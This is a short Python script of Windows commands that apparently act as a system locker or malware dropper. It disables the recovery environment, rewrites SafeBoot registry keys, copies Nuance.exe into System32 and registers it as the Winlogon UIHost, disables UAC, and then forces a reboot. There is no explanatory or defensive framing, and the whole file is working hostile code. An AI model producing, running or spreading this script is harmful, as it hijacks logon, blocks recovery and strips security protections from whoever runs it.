import os

os.system("reagentc /disable")

os.system('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\SafeBoot" /v "Option" /t REG_SZ /d "No" /f')
os.system('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Minimal" /f')
os.system('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Network" /f')

os.system('copy "C:\\Nuance.exe" "C:\\Windows\\System32\\"')

os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v UIHost /t REG_SZ /d "C:\\Windows\\System32\\Nuance.exe" /f')

os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v LogonType /t REG_DWORD /d 0 /f')
os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v EnableLUA /t REG_DWORD /d 0 /f')

os.system("shutdown /r /t 0")